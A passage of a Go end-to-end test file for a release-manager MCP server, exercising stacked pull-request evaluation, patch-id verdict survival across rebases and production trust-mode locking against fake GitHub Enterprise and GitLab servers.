package e2e

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.ibm.com/ling-li2/QA/packages/relman/internal/domain"
	"github.ibm.com/ling-li2/QA/packages/relman/internal/forge/github"
	"github.ibm.com/ling-li2/QA/packages/relman/internal/forge/gitlab"
	"github.ibm.com/ling-li2/QA/packages/relman/internal/mcp"
	"github.ibm.com/ling-li2/QA/packages/relman/internal/policy"
	"github.ibm.com/ling-li2/QA/packages/relman/internal/store"
)

const (
	testGHESToken   = "secret-ghes-e2e-token"
	testGitLabToken = "secret-gitlab-e2e-token"
)

type dualForgeHarness struct {
	t         *testing.T
	dbPath    string
	tsvPath   string
	store     *store.SQLiteStore
	ghes      *FakeGHES
	gitlab    *FakeGitLab
	ghAdapter *github.Adapter
	glAdapter *gitlab.Adapter
	engine    *policy.Engine
	mcpServer *mcp.Server
	httpSrv   *httptest.Server
	httpURL   string
	client    *http.Client
}

func newDualForgeHarness(t *testing.T, defaultPolicy domain.PolicyConfig) *dualForgeHarness {
	t.Helper()

	dir := t.TempDir()
	dbPath := filepath.Join(dir, "relman.db")
	tsvPath := filepath.Join(dir, "decisions.tsv")

	st, err := store.Open(dbPath, tsvPath)
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	// Register store cleanup before HTTP/stdio cleanups so LIFO closes servers first.
	t.Cleanup(func() {
		if cerr := st.Close(); cerr != nil {
			t.Errorf("close SQLiteStore: %v", cerr)
		}
	})

	ghes := NewFakeGHES(t, testGHESToken)
	gl := NewFakeGitLab(t, testGitLabToken)

	ghAdapter, err := github.New(github.Config{
		Host:       "github.ibm.com",
		BaseURL:    ghes.BaseURL(),
		GraphQLURL: ghes.GraphQLURL(),
		Token:      testGHESToken,
	})
	if err != nil {
		t.Fatalf("github.New: %v", err)
	}

	glAdapter, err := gitlab.New(gitlab.Config{
		Host:    "gitlab.sgts.gov",
		BaseURL: gl.BaseURL(),
		Token:   testGitLabToken,
	})
	if err != nil {
		t.Fatalf("gitlab.New: %v", err)
	}

	eng := policy.NewEngine()
	mcpSrv := mcp.NewServer(mcp.Dependencies{
		Store:  st,
		Policy: eng,
		ResolveForge: func(repo domain.RepoRef) (domain.ForgeAdapter, error) {
			switch repo.Forge {
			case domain.ForgeGitHub:
				return ghAdapter, nil
			case domain.ForgeGitLab:
				return glAdapter, nil
			default:
				return nil, fmt.Errorf("unsupported forge %q", repo.Forge)
			}
		},
		DefaultPolicy: defaultPolicy,
	})

	httpSrv := httptest.NewServer(mcpSrv.HTTPHandler())
	t.Cleanup(func() {
		httpSrv.CloseClientConnections()
		httpSrv.Close()
	})

	return &dualForgeHarness{
		t:         t,
		dbPath:    dbPath,
		tsvPath:   tsvPath,
		store:     st,
		ghes:      ghes,
		gitlab:    gl,
		ghAdapter: ghAdapter,
		glAdapter: glAdapter,
		engine:    eng,
		mcpServer: mcpSrv,
		httpSrv:   httpSrv,
		httpURL:   httpSrv.URL,
		client:    &http.Client{Timeout: 10 * time.Second},
	}
}

func (h *dualForgeHarness) postMCP(req mcp.Request) (int, []byte) {
	h.t.Helper()
	payload, err := json.Marshal(req)
	if err != nil {
		h.t.Fatalf("marshal MCP request: %v", err)
	}
	resp, err := h.client.Post(h.httpURL, "application/json", bytes.NewReader(payload))
	if err != nil {
		h.t.Fatalf("POST MCP HTTP %s: %v", req.Method, err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if err != nil {
		h.t.Fatalf("read MCP HTTP response: %v", err)
	}
	return resp.StatusCode, body
}

func (h *dualForgeHarness) initMCPHTTP() {
	h.t.Helper()

	initParams, _ := json.Marshal(mcp.InitializeParams{
		ProtocolVersion: mcp.MCPProtocolVersion,
		ClientInfo:      &mcp.ClientInfo{Name: "e2e-http-client", Version: "1.0.0"},
	})
	status, body := h.postMCP(mcp.Request{
		JSONRPC: mcp.JSONRPCVersion,
		ID:      json.RawMessage(`1`),
		Method:  "initialize",
		Params:  initParams,
	})
	if status != http.StatusOK {
		h.t.Fatalf("MCP HTTP initialize status = %d, body = %s", status, string(body))
	}
	var initResp struct {
		Error  *mcp.RPCError        `json:"error"`
		Result mcp.InitializeResult `json:"result"`
	}
	if err := json.Unmarshal(body, &initResp); err != nil {
		h.t.Fatalf("decode MCP HTTP initialize: %v", err)
	}
	if initResp.Error != nil || initResp.Result.ServerInfo.Name != "relman" {
		h.t.Fatalf("unexpected MCP HTTP initialize result: %+v", initResp)
	}

	notifStatus, _ := h.postMCP(mcp.Request{
		JSONRPC: mcp.JSONRPCVersion,
		Method:  "notifications/initialized",
	})
	if notifStatus != http.StatusAccepted {
		h.t.Fatalf("MCP HTTP notifications/initialized status = %d, want 202", notifStatus)
	}
}

func callMCPToolHTTP[Out any](t *testing.T, h *dualForgeHarness, id int, name string, args any) (Out, mcp.ToolCallResult) {
	t.Helper()
	var out Out

	rawArgs, err := json.Marshal(args)
	if err != nil {
		t.Fatalf("marshal args for %s: %v", name, err)
	}
	rawParams, err := json.Marshal(mcp.ToolCallParams{
		Name:      name,
		Arguments: rawArgs,
	})
	if err != nil {
		t.Fatalf("marshal params for %s: %v", name, err)
	}

	status, body := h.postMCP(mcp.Request{
		JSONRPC: mcp.JSONRPCVersion,
		ID:      json.RawMessage(fmt.Sprintf("%d", id)),
		Method:  "tools/call",
		Params:  rawParams,
	})
	if status != http.StatusOK {
		t.Fatalf("MCP HTTP tool %s status = %d, body = %s", name, status, string(body))
	}

	var rpcResp struct {
		Error  *mcp.RPCError      `json:"error"`
		Result mcp.ToolCallResult `json:"result"`
	}
	if err := json.Unmarshal(body, &rpcResp); err != nil {
		t.Fatalf("decode MCP HTTP response for %s: %v", name, err)
	}
	if rpcResp.Error != nil {
		t.Fatalf("MCP HTTP RPC error for %s: %+v", name, rpcResp.Error)
	}

	if !rpcResp.Result.IsError && len(rpcResp.Result.Content) > 0 {
		if err := json.Unmarshal([]byte(rpcResp.Result.Content[0].Text), &out); err != nil {
			t.Fatalf("decode tool %s output JSON %q: %v", name, rpcResp.Result.Content[0].Text, err)
		}
	}
	return out, rpcResp.Result
}

type stdioMCPClient struct {
	t      *testing.T
	cancel context.CancelFunc
	inW    *io.PipeWriter
	outR   *io.PipeReader
	reader *bufio.Reader
	done   chan error
	closed bool
}

func startStdioMCPClient(t *testing.T, srv *mcp.Server) *stdioMCPClient {
	t.Helper()
	ctx, cancel := context.WithCancel(context.Background())
	inR, inW := io.Pipe()
	outR, outW := io.Pipe()
	done := make(chan error, 1)

	go func() {
		defer outW.Close()
		done <- srv.ServeStdio(ctx, inR, outW)
	}()

	c := &stdioMCPClient{
		t:      t,
		cancel: cancel,
		inW:    inW,
		outR:   outR,
		reader: bufio.NewReader(outR),
		done:   done,
	}
	t.Cleanup(c.Close)
	return c
}

func (c *stdioMCPClient) Close() {
	if c.closed {
		return
	}
	c.closed = true
	c.cancel()
	_ = c.inW.Close()
	_ = c.outR.Close()
	select {
	case err := <-c.done:
		if err != nil {
			c.t.Errorf("ServeStdio exit error: %v", err)
		}
	case <-time.After(5 * time.Second):
		c.t.Errorf("ServeStdio did not exit within timeout")
	}
}

func (c *stdioMCPClient) roundTrip(req mcp.Request) []byte {
	c.t.Helper()
	line, err := json.Marshal(req)
	if err != nil {
		c.t.Fatalf("marshal stdio request: %v", err)
	}
	line = append(line, '\n')
	if _, err := c.inW.Write(line); err != nil {
		c.t.Fatalf("write stdio request: %v", err)
	}
	if req.IsNotification() {
		return nil
	}
	respLine, err := c.reader.ReadBytes('\n')
	if err != nil {
		c.t.Fatalf("read stdio response for %s: %v", req.Method, err)
	}
	return respLine
}

func (c *stdioMCPClient) Initialize() {
	c.t.Helper()
	initParams, _ := json.Marshal(mcp.InitializeParams{
		ProtocolVersion: mcp.MCPProtocolVersion,
		ClientInfo:      &mcp.ClientInfo{Name: "e2e-stdio-client", Version: "1.0.0"},
	})
	respBytes := c.roundTrip(mcp.Request{
		JSONRPC: mcp.JSONRPCVersion,
		ID:      json.RawMessage(`10`),
		Method:  "initialize",
		Params:  initParams,
	})
	var initResp struct {
		Error  *mcp.RPCError        `json:"error"`
		Result mcp.InitializeResult `json:"result"`
	}
	if err := json.Unmarshal(respBytes, &initResp); err != nil {
		c.t.Fatalf("decode stdio initialize: %v", err)
	}
	if initResp.Error != nil || initResp.Result.ProtocolVersion != mcp.MCPProtocolVersion {
		c.t.Fatalf("unexpected stdio initialize: %+v", initResp)
	}
	c.roundTrip(mcp.Request{
		JSONRPC: mcp.JSONRPCVersion,
		Method:  "notifications/initialized",
	})
}

func callMCPToolStdio[Out any](t *testing.T, c *stdioMCPClient, id int, name string, args any) (Out, mcp.ToolCallResult) {
	t.Helper()
	var out Out

	rawArgs, err := json.Marshal(args)
	if err != nil {
		t.Fatalf("marshal stdio args for %s: %v", name, err)
	}
	rawParams, err := json.Marshal(mcp.ToolCallParams{
		Name:      name,
		Arguments: rawArgs,
	})
	if err != nil {
		t.Fatalf("marshal stdio params for %s: %v", name, err)
	}

	respBytes := c.roundTrip(mcp.Request{
		JSONRPC: mcp.JSONRPCVersion,
		ID:      json.RawMessage(fmt.Sprintf("%d", id)),
		Method:  "tools/call",
		Params:  rawParams,
	})
	var rpcResp struct {
		Error  *mcp.RPCError      `json:"error"`
		Result mcp.ToolCallResult `json:"result"`
	}
	if err := json.Unmarshal(respBytes, &rpcResp); err != nil {
		t.Fatalf("decode stdio tool response for %s: %v", name, err)
	}
	if rpcResp.Error != nil {
		t.Fatalf("stdio RPC error for %s: %+v", name, rpcResp.Error)
	}
	if !rpcResp.Result.IsError && len(rpcResp.Result.Content) > 0 {
		if err := json.Unmarshal([]byte(rpcResp.Result.Content[0].Text), &out); err != nil {
			t.Fatalf("decode stdio tool %s output JSON %q: %v", name, rpcResp.Result.Content[0].Text, err)
		}
	}
	return out, rpcResp.Result
}

type mcpStackEvalOutput struct {
	Repo            string               `json:"repo"`
	CRCount         int                  `json:"crCount"`
	Status          domain.VerdictStatus `json:"status"`
	ExitCode        int                  `json:"exitCode"`
	EffectiveTrust  domain.TrustMode     `json:"effectiveTrust"`
	Blocker         *domain.MergeBlocker `json:"blocker"`
	VerifiedRunIDs  []int                `json:"verifiedRunIds"`
	CeilingCRNumber *int                 `json:"ceilingCrNumber"`
	PendingCRNumber *int                 `json:"pendingCrNumber"`
}

type mcpCREvalOutput struct {
	Repo            string               `json:"repo"`
	Status          domain.VerdictStatus `json:"status"`
	ExitCode        int                  `json:"exitCode"`
	EffectiveTrust  domain.TrustMode     `json:"effectiveTrust"`
	Blocker         *domain.MergeBlocker `json:"blocker"`
	VerifiedRunIDs  []int                `json:"verifiedRunIds"`
	CeilingCRNumber *int                 `json:"ceilingCrNumber"`
}

type mcpTrustOutput struct {
	TrustMode      domain.TrustMode `json:"trustMode"`
	EffectiveTrust domain.TrustMode `json:"effectiveTrust"`
	ProdPolicyLock bool             `json:"prodPolicyLock"`
}

type mcpStatusOutput struct {
	Andon               domain.AndonState `json:"andon"`
	TrustMode           domain.TrustMode  `json:"trustMode"`
	EffectiveTrust      domain.TrustMode  `json:"effectiveTrust"`
	ProdPolicyLock      bool              `json:"prodPolicyLock"`
	RecentDecisionCount int               `json:"recentDecisionCount"`
}

type mcpDecisionsOutput struct {
	Count     int                  `json:"count"`
	Decisions []domain.DecisionRow `json:"decisions"`
}

func boolPtr(v bool) *bool {
	return &v
}

func toolErrText(res mcp.ToolCallResult) string {
	if len(res.Content) == 0 {
		return ""
	}
	return res.Content[0].Text
}

func TestE2EGHESStackedReleaseAndRebasePatchIDSurvival(t *testing.T) {
	ctx := context.Background()
	h := newDualForgeHarness(t, domain.PolicyConfig{
		Mode:                       domain.TrustAuto,
		RequiredCFLevel:            domain.CFLevel1,
		Env:                        domain.EnvStaging,
		RequireIndependentVerifier: true,
	})
	h.initMCPHTTP()

	ghRepo := domain.RepoRef{
		Forge:     domain.ForgeGitHub,
		Host:      "github.ibm.com",
		Namespace: "ling-li2",
		Name:      "ReleaseManager",
	}

	diffPR1 := `diff --git a/internal/config.go b/internal/config.go
index 1111111..2222222 100644
--- a/internal/config.go
+++ b/internal/config.go
@@ -10,3 +10,4 @@ func Load() {
 	initDefaults()
+	validateHost()
 }
`
	diffPR2Before := `diff --git a/internal/runner.go b/internal/runner.go
index 3333333..4444444 100644
--- a/internal/runner.go
+++ b/internal/runner.go
@@ -15,3 +15,4 @@ func Execute() {
 	prepare()
+	emitEvidence()
 }
`
	diffPR2CleanRebase := strings.ReplaceAll(`diff --git a/internal/runner.go b/internal/runner.go
index aaaaaaa..bbbbbbb 100644
--- a/internal/runner.go
+++ b/internal/runner.go
@@ -48,3 +48,4 @@ func Execute() {
 	prepare()
+	emitEvidence()
 }
`, "\n", "\r\n")

	diffPR3 := `diff --git a/internal/summary.go b/internal/summary.go
index 5555555..6666666 100644
--- a/internal/summary.go
+++ b/internal/summary.go
@@ -5,3 +5,4 @@ func Format() {
 	renderHeader()
+	renderFooter()
 }
`

	patchID1, err := policy.GitPatchID(ctx, diffPR1)
	if err != nil {
		t.Fatalf("GitPatchID(PR1): %v", err)
	}
	patchID2Before, err := policy.GitPatchID(ctx, diffPR2Before)
	if err != nil {
		t.Fatalf("GitPatchID(PR2 before): %v", err)
	}
	patchID2After, err := policy.GitPatchID(ctx, diffPR2CleanRebase)
	if err != nil {
		t.Fatalf("GitPatchID(PR2 rebased): %v", err)
	}
	if patchID2Before != patchID2After {
		t.Fatalf("clean rebase changed git patch-id: %s != %s", patchID2Before, patchID2After)
	}
	if policy.CanonicalPatchHash(diffPR2Before) != policy.CanonicalPatchHash(diffPR2CleanRebase) {
		t.Fatal("clean rebase changed CanonicalPatchHash")
	}
	patchID3, err := policy.GitPatchID(ctx, diffPR3)
	if err != nil {
		t.Fatalf("GitPatchID(PR3): %v", err)
	}

	// Build 3-PR stack (#1 <- #2 <- #3) on Fake GHES:
	// - #1 has an unresolved bot review thread and a failing check-run.
	// - #2 is clean and mergeable.
	// - #3 has a merge conflict.
	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         1,
		Title:          "feat(core): validate GHES host config",
		Author:         "dev-alice",
		BaseBranch:     "main",
		HeadBranch:     "feat/1-host-config",
		HeadSHA:        "sha-pr1-v1",
		Mergeable:      boolPtr(true),
		MergeableState: "clean",
		Reviews: []GHESReview{
			{ID: 101, AuthorLogin: "reviewer-bob", State: "APPROVED"},
		},
		Threads: []*GHESThread{
			{
				ID:         "th-pr1-bot",
				IsResolved: false,
				Comments: []GHESThreadComment{
					{
						AuthorType:  "Bot",
						AuthorLogin: "copilot[bot]",
						Body:        "Ensure nil guard before reading host config.",
						Path:        "internal/config.go",
						Line:        42,
					},
				},
			},
		},
	})
	passingCF1Runs := func() []GHESCheckRun {
		return []GHESCheckRun{
			{Name: "semgrep-sast", Status: "completed", Conclusion: "success"},
			{Name: "kics-iac-sast", Status: "completed", Conclusion: "success"},
			{Name: "trivy-fs-sca", Status: "completed", Conclusion: "success"},
			{Name: "gitleaks-secret", Status: "completed", Conclusion: "success"},
			{Name: "unit-tests", Status: "completed", Conclusion: "success"},
		}
	}

	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-pr1-v1", []GHESCheckRun{
		{Name: "semgrep-sast", Status: "completed", Conclusion: "failure"},
		{Name: "kics-iac-sast", Status: "completed", Conclusion: "success"},
		{Name: "trivy-fs-sca", Status: "completed", Conclusion: "success"},
		{Name: "gitleaks-secret", Status: "completed", Conclusion: "success"},
		{Name: "unit-tests", Status: "completed", Conclusion: "success"},
	})
	h.ghes.SetCommitStatuses("ling-li2", "ReleaseManager", "sha-pr1-v1", []GHESCommitStatus{
		{Context: "ci/lint", State: "success"},
	})

	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         2,
		Title:          "feat(core): emit verification evidence",
		Author:         "dev-alice",
		BaseBranch:     "feat/1-host-config",
		HeadBranch:     "feat/2-evidence",
		HeadSHA:        "sha-pr2-v1",
		Mergeable:      boolPtr(true),
		MergeableState: "clean",
		Reviews: []GHESReview{
			{ID: 201, AuthorLogin: "reviewer-bob", State: "APPROVED"},
		},
	})
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-pr2-v1", passingCF1Runs())

	h.ghes.AddPR("ling-li2", "ReleaseManager", &GHESPR{
		Number:         3,
		Title:          "feat(ui): render decision footer",
		Author:         "dev-alice",
		BaseBranch:     "feat/2-evidence",
		HeadBranch:     "feat/3-footer",
		HeadSHA:        "sha-pr3-v1",
		Mergeable:      boolPtr(false),
		MergeableState: "dirty",
		Reviews: []GHESReview{
			{ID: 301, AuthorLogin: "reviewer-bob", State: "APPROVED"},
		},
	})
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-pr3-v1", passingCF1Runs())

	// Verify ListOpenChangeRequests infers stack ParentNumber links (#1 <- #2 <- #3).
	listed, err := h.ghAdapter.ListOpenChangeRequests(ctx, ghRepo)
	if err != nil {
		t.Fatalf("ListOpenChangeRequests: %v", err)
	}
	if len(listed) != 3 {
		t.Fatalf("open CR count = %d, want 3", len(listed))
	}
	for _, cr := range listed {
		switch cr.Number {
		case 1:
			if cr.ParentNumber != nil {
				t.Fatalf("PR #1 ParentNumber = %v, want nil", *cr.ParentNumber)
			}
			if len(cr.Threads) != 1 || !cr.Threads[0].IsBot || cr.Threads[0].Resolved {
				t.Fatalf("PR #1 bot thread mismatch: %+v", cr.Threads)
			}
		case 2:
			if cr.ParentNumber == nil || *cr.ParentNumber != 1 {
				t.Fatalf("PR #2 ParentNumber = %v, want 1", cr.ParentNumber)
			}
		case 3:
			if cr.ParentNumber == nil || *cr.ParentNumber != 2 {
				t.Fatalf("PR #3 ParentNumber = %v, want 2", cr.ParentNumber)
			}
		}
	}

	// Cross-stack tier-major precedence: Tier 1 conflict on #3 MUST precede Tier 2 thread on #1.
	eval1, res1 := callMCPToolHTTP[mcpStackEvalOutput](t, h, 2, "relman_evaluate_stack", map[string]any{
		"repo": ghRepo,
	})
	if res1.IsError {
		t.Fatalf("relman_evaluate_stack failed: %s", toolErrText(res1))
	}
	if eval1.Status != domain.StatusBlocker || eval1.ExitCode != 2 || eval1.Blocker == nil ||
		eval1.Blocker.Kind != domain.BlockerMergeConflicts || eval1.Blocker.CRNumber != 3 {
		t.Fatalf("expected Tier 1 conflict on PR #3 (exit 2), got %+v", eval1)
	}

	// Resolve PR #3 conflict -> Tier 2 unresolved thread on PR #1 surfaces next (Exit 3).
	h.ghes.SetPRConflict("ling-li2", "ReleaseManager", 3, false)
	eval2, res2 := callMCPToolHTTP[mcpStackEvalOutput](t, h, 3, "relman_evaluate_stack", map[string]any{
		"repo": ghRepo,
	})
	if res2.IsError {
		t.Fatalf("relman_evaluate_stack failed: %s", toolErrText(res2))
	}
	if eval2.Status != domain.StatusBlocker || eval2.ExitCode != 3 || eval2.Blocker == nil ||
		eval2.Blocker.Kind != domain.BlockerReviewThreads || eval2.Blocker.CRNumber != 1 {
		t.Fatalf("expected Tier 2 review thread on PR #1 (exit 3), got %+v", eval2)
	}

	// Reply and resolve PR #1 review thread via ForgeAdapter -> Tier 3A failing check surfaces (Exit 4).
	if err := h.ghAdapter.ReplyToThread(ctx, ghRepo, 1, "th-pr1-bot", "Added nil guard in sha-pr1-v1."); err != nil {
		t.Fatalf("ReplyToThread: %v", err)
	}
	if err := h.ghAdapter.ResolveThread(ctx, ghRepo, 1, "th-pr1-bot"); err != nil {
		t.Fatalf("ResolveThread: %v", err)
	}
	eval3, _ := callMCPToolHTTP[mcpStackEvalOutput](t, h, 4, "relman_evaluate_stack", map[string]any{
		"repo": ghRepo,
	})
	if eval3.Status != domain.StatusBlocker || eval3.ExitCode != 4 || eval3.Blocker == nil ||
		eval3.Blocker.Kind != domain.BlockerFailingChecks || eval3.Blocker.CRNumber != 1 {
		t.Fatalf("expected Tier 3A failing check on PR #1 (exit 4), got %+v", eval3)
	}

	// Fix PR #1 failing check.
	h.ghes.SetCheckRuns("ling-li2", "ReleaseManager", "sha-pr1-v1", passingCF1Runs())

	// Record independent verdicts for PR #1 and PR #3, leaving PR #2 unverified.
	_, v1Res := callMCPToolHTTP[map[string]any](t, h, 5, "relman_record_verdict", map[string]any{
		"repo":          ghRepo,
		"crNumber":      1,
		"headSha":       "sha-pr1-v1",
		"patchId":       patchID1,
		"level":         domain.VerifyLiveUI,
		"verifierActor": "verifier-carol",
		"verifierModel": "gemini-4-neon",
		"authorActor":   "dev-alice",
		"summary":       "PR #1 verified live",
		"evidencePaths": []string{"proof/pr1-ui.png"},
	})
	if v1Res.IsError {
		t.Fatalf("record verdict PR #1: %s", toolErrText(v1Res))
	}
	_, v3Res := callMCPToolHTTP[map[string]any](t, h, 6, "relman_record_verdict", map[string]any{
		"repo":          ghRepo,
		"crNumber":      3,
		"headSha":       "sha-pr3-v1",
		"patchId":       patchID3,
		"level":         domain.VerifyUnitTest,
		"verifierActor": "verifier-carol",
		"authorActor":   "dev-alice",
		"summary":       "PR #3 verified unit tests",
	})
	if v3Res.IsError {
		t.Fatalf("record verdict PR #3: %s", toolErrText(v3Res))
	}

	// Contiguous Verified Run Ceiling Rule: VerifiedRunIDs=[1], CeilingCRNumber=2.
	ceilingEval, _ := callMCPToolHTTP[mcpStackEvalOutput](t, h, 7, "relman_evaluate_stack", map[string]any{
		"repo": ghRepo,
	})
	if ceilingEval.Status != domain.StatusReady || ceilingEval.ExitCode != 0 {
		t.Fatalf("expected READY exit 0 with verified bottom PR #1, got %+v", ceilingEval)
	}
	if len(ceilingEval.VerifiedRunIDs) != 1 || ceilingEval.VerifiedRunIDs[0] != 1 {
		t.Fatalf("VerifiedRunIDs = %v, want [1]", ceilingEval.VerifiedRunIDs)
	}
	if ceilingEval.CeilingCRNumber == nil || *ceilingEval.CeilingCRNumber != 2 {
		t.Fatalf("CeilingCRNumber = %v, want 2", ceilingEval.CeilingCRNumber)
	}

	// Merge ONLY PR #1 bottom-up via ForgeAdapter and read back CRMerged state.
	mergeRes, err := h.ghAdapter.MergeChangeRequest(ctx, ghRepo, 1, domain.MergeOptions{
		Method:      domain.MergeMethodSquash,
		ExpectedSHA: "sha-pr1-v1",
		CommitTitle: "feat(core): validate GHES host config (#1)",
	})
	if err != nil {
		t.Fatalf("MergeChangeRequest(#1): %v", err)
	}
	if !mergeRes.Merged || mergeRes.Queued {
		t.Fatalf("expected immediate merge for #1, got %+v", mergeRes)
	}

	readback1, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 1)
	if err != nil {
		t.Fatalf("GetChangeRequest(#1) readback: %v", err)
	}
	if readback1.State != domain.CRMerged || readback1.MergedAt == nil {
		t.Fatalf("readback #1 state = %q mergedAt = %v, want merged", readback1.State, readback1.MergedAt)
	}
	rawPR1, ok := h.ghes.PRSnapshot("ling-li2", "ReleaseManager", 1)
	if !ok || rawPR1.State != "closed" || !rawPR1.Merged || rawPR1.MergedAt == nil {
		t.Fatalf("FakeGHES snapshot for #1 = %+v, want closed+merged+merged_at", rawPR1)
	}

	// Retarget PR #2 base to main via ForgeAdapter.RetargetBase.
	if err := h.ghAdapter.RetargetBase(ctx, ghRepo, 2, "main"); err != nil {
		t.Fatalf("RetargetBase(#2 -> main): %v", err)
	}
	retargeted2, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 2)
	if err != nil {
		t.Fatalf("GetChangeRequest(#2) after retarget: %v", err)
	}
	if retargeted2.BaseBranch != "main" {
		t.Fatalf("PR #2 BaseBranch = %q, want main", retargeted2.BaseBranch)
	}

	// Verify PR #2 before clean rebase, recording its PatchID-keyed verdict on sha-pr2-v1.
	_, v2Res := callMCPToolHTTP[map[string]any](t, h, 8, "relman_record_verdict", map[string]any{
		"repo":          ghRepo,
		"crNumber":      2,
		"headSha":       "sha-pr2-v1",
		"patchId":       patchID2Before,
		"level":         domain.VerifyUnitTest,
		"verifierActor": "verifier-carol",
		"authorActor":   "dev-alice",
		"summary":       "PR #2 verified before clean rebase",
	})
	if v2Res.IsError {
		t.Fatalf("record verdict PR #2: %s", toolErrText(v2Res))
	}

	// Simulate clean rebase of PR #2 onto main: NEW HeadSHA while preserving git patch-id.
	h.ghes.RebasePR("ling-li2", "ReleaseManager", 2, "sha-pr2-rebased", true)

	openAfterMerge, err := h.ghAdapter.ListOpenChangeRequests(ctx, ghRepo)
	if err != nil {
		t.Fatalf("ListOpenChangeRequests after merge+rebase: %v", err)
	}
	if len(openAfterMerge) != 2 {
		t.Fatalf("open CR count after merging #1 = %d, want 2", len(openAfterMerge))
	}

	patchByNum := map[int]string{
		2: patchID2After,
		3: patchID3,
	}
	entries := make([]domain.StackEntry, 0, len(openAfterMerge))
	for _, cr := range openAfterMerge {
		cr.PatchID = patchByNum[cr.Number]
		v, err := h.store.VerdictByPatchID(ctx, ghRepo, cr.PatchID)
		if err != nil {
			t.Fatalf("VerdictByPatchID(#%d): %v", cr.Number, err)
		}
		if v == nil {
			t.Fatalf("expected persisted PatchID verdict for CR #%d", cr.Number)
		}
		if cr.Number == 2 {
			if cr.HeadSHA != "sha-pr2-rebased" || v.HeadSHA != "sha-pr2-v1" {
				t.Fatalf("expected rebased HeadSHA mismatch with original verdict: cr=%s verdict=%s", cr.HeadSHA, v.HeadSHA)
			}
			if !policy.VerdictMatchesCR(v, cr) {
				t.Fatal("expected PR #2 verdict to survive clean rebase via identical PatchID")
			}
			modifiedCR := cr
			modifiedCR.PatchID = "semantic-change-different-patch"
			if policy.VerdictMatchesCR(v, modifiedCR) {
				t.Fatal("expected modified PatchID to invalidate prior verdict")
			}
		}
		entries = append(entries, domain.StackEntry{CR: cr, Verdict: v})
	}

	postRebaseDecision := h.engine.EvaluateStack(entries, domain.PolicyConfig{
		Mode:                       domain.TrustAuto,
		RequiredCFLevel:            domain.CFLevel1,
		Env:                        domain.EnvStaging,
		RequireIndependentVerifier: true,
	}, domain.AndonState{})
	if postRebaseDecision.Status != domain.StatusReady || postRebaseDecision.ExitCode != 0 {
		t.Fatalf("expected READY after clean rebase without re-verifying, got %+v", postRebaseDecision)
	}
	if len(postRebaseDecision.VerifiedRunIDs) != 2 || postRebaseDecision.VerifiedRunIDs[0] != 2 || postRebaseDecision.VerifiedRunIDs[1] != 3 {
		t.Fatalf("VerifiedRunIDs = %v, want [2 3]", postRebaseDecision.VerifiedRunIDs)
	}
	if postRebaseDecision.CeilingCRNumber != nil {
		t.Fatalf("CeilingCRNumber = %v, want nil", postRebaseDecision.CeilingCRNumber)
	}

	// Verify PostComment on GHES PR #2.
	if err := h.ghAdapter.PostComment(ctx, ghRepo, 2, "Clean rebase preserved patch-id verdict."); err != nil {
		t.Fatalf("PostComment(#2): %v", err)
	}
	if comments := h.ghes.Comments("ling-li2", "ReleaseManager", 2); len(comments) != 1 {
		t.Fatalf("expected 1 comment on PR #2, got %v", comments)
	}

	// Exercise transient HTTP error injection and deterministic backoff/query-failure policy.
	h.ghes.InjectTransientError("/pulls/2", 2, http.StatusBadGateway, "upstream 502")
	for attempt := 1; attempt <= 2; attempt++ {
		_, qErr := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 2)
		if qErr == nil {
			t.Fatalf("attempt %d: expected injected 502 error", attempt)
		}
		qDec := policy.QueryFailureDecision(attempt, 3, qErr, domain.PolicyConfig{
			Mode:           domain.TrustAuto,
			Env:            domain.EnvProd,
			ProdPolicyLock: true,
		})
		if qDec.Status != domain.StatusWaiting || qDec.EffectiveTrust != domain.TrustSupervised {
			t.Fatalf("attempt %d: got %+v, want WAITING + TrustSupervised", attempt, qDec)
		}
	}
	if _, err := h.ghAdapter.GetChangeRequest(ctx, ghRepo, 2); err != nil {
		t.Fatalf("expected recovery after transient 502 cleared, got %v", err)
	}
}

func TestE2ESHIPHATSGitLabCFLevel4GovPolicyLockAndSoD(t *testing.T) {
	ctx := context.Background()
	h := newDualForgeHarness(t, domain.PolicyConfig{
		Mode:                       domain.TrustAuto,
		Env:                        domain.EnvProd,
		ProdPolicyLock:             true,
		RequiredCFLevel:            domain.CFLevel4,
		RequireIndependentVerifier: true,
	})
	h.initMCPHTTP()

	glRepo := domain.RepoRef{
		Forge:     domain.ForgeGitLab,
		Host:      "gitlab.sgts.gov",
		Namespace: "sgts/agency",
		Name:      "portal",
	}

	// Configure TrustAuto via MCP and verify ProdPolicyLock clamps EffectiveTrust -> TrustSupervised.
	trustOut, trustRes := callMCPToolHTTP[mcpTrustOutput](t, h, 2, "relman_set_trust_mode", map[string]any{
		"mode":         domain.TrustAuto,
		"actor":        "platform-lead",
		"reason":       "attempt auto in prod",
		"targetBranch": "main",
	})
	if trustRes.IsError {
		t.Fatalf("relman_set_trust_mode failed: %s", toolErrText(trustRes))
	}
	if trustOut.TrustMode != domain.TrustAuto || trustOut.EffectiveTrust != domain.TrustSupervised || !trustOut.ProdPolicyLock {
		t.Fatalf("expected TrustAuto clamped to TrustSupervised, got %+v", trustOut)
	}

	statusOut, statusRes := callMCPToolHTTP[mcpStatusOutput](t, h, 3, "relman_status", map[string]any{
		"targetBranch": "main",
		"env":          domain.EnvProd,
	})
	if statusRes.IsError {
		t.Fatalf("relman_status failed: %s", toolErrText(statusRes))
	}
	if statusOut.EffectiveTrust != domain.TrustSupervised {
		t.Fatalf("status EffectiveTrust = %q, want supervised", statusOut.EffectiveTrust)
	}

	// Seed 3-level subgroup project sgts/agency/portal with MR #42 missing SBOM/SLSA jobs.
	h.gitlab.AddProject("sgts/agency/portal")
	h.gitlab.AddMR("sgts/agency/portal", &GLMR{
		IID:                 42,
		Title:               "feat(portal): release candidate v1.4",
		SourceBranch:        "feat/rc-1.4",
